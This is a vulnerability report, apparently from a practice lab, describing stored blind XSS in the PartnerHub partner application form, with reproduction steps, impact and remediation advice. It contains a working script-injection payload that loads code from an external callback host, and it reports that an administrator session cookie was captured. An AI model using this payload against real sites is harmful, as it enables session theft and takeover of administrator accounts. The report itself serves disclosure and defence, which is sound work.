## Title
Blind XSS - PartnerHub Partner Portal

## Description
A Stored Blind Cross-Site Scripting (XSS) vulnerability was discovered in the PartnerHub partner application process. Malicious input entered into the application fields is saved and later executed when an administrator views the submitted application. The execution is confirmed by an external callback received through XSS.Report.

**Affected URL:** https://partnerhub.pwnedbox.site/apply.php?type=reseller  
**Administrative URL:** https://partnerhub.pwnedbox.site/admin/view.php?id=2

## Steps to Reproduce
1. Navigate to the PartnerHub reseller application page.
2. Insert the supplied XSS payload into the Company Name, Country / Region, and Full Name fields.
3. Complete the remaining mandatory fields and submit the application.
4. Access the administrative dashboard and find the newly submitted application.
5. Open its details and monitor the XSS.Report dashboard for an incoming callback.

## POC (Proof of Concept)

**Target URL:** https://partnerhub.pwnedbox.site/apply.php?type=reseller

**Affected Functionality:** Partner application submission and administrative application review.

**Injection Points:** Company Name, Country / Region, and Full Name.

**Payload:**
```html
'"><script src=https://xss.report/c/hakama6969></script>
```

**Observed Result:**

The application was accepted, and the confirmation page displayed the submitted content along with application reference `PH-2094389C`. The submitted values were also visible in the administrative interface.

When the administrator opened the application details, the injected script executed and generated an external callback.

The supplied callback evidence showed:
- **Execution URL:** `https://partnerhub.pwnedbox.site/admin/view.php?id=2`
- **Application Reference:** `PH-2094389C`
- **Cookie Information:** The XSS.Report record indicated that a `PHPSESSID` cookie was captured.
- **Execution Context:** The administrator's application-details page.

The cookie capture indicates exposure of session information. However, successful reuse of the captured cookie or actual session takeover was not demonstrated.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/ed7041bd-9f9b-4721-9f50-d307ba6ad8ea" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/6ebcd0ea-4732-44f0-b41a-2b93dcd9556d" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/f8c2eead-da83-469e-9dc5-d59fe19e8f68" />

## Impact
An attacker could submit a malicious partner application that triggers JavaScript execution when an administrator reviews its details.

Potential consequences include:
- Exposure of administrator session-cookie information when accessible to JavaScript.
- Potential session hijacking if the captured cookie is valid and reusable.
- Unauthorized actions through the administrator's authenticated session, depending on application protections.
- Exposure of sensitive information available within the administrative interface.
- Manipulation of administrative page content through injected scripts.

## Remediation
1. Apply context-aware output encoding to all submitted application fields before displaying them in the administrative interface.
2. Treat Company Name, Country / Region, Full Name, and other submitted values as untrusted data.
3. Use a trusted allowlist-based HTML sanitizer if accepting HTML content is necessary.
4. Avoid inserting user-controlled values directly into executable HTML, JavaScript, or DOM contexts.
5. Configure session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
6. Implement a restrictive Content Security Policy (CSP) to reduce the impact of injected scripts.
7. Review previously stored applications and safely handle any malicious content already present.
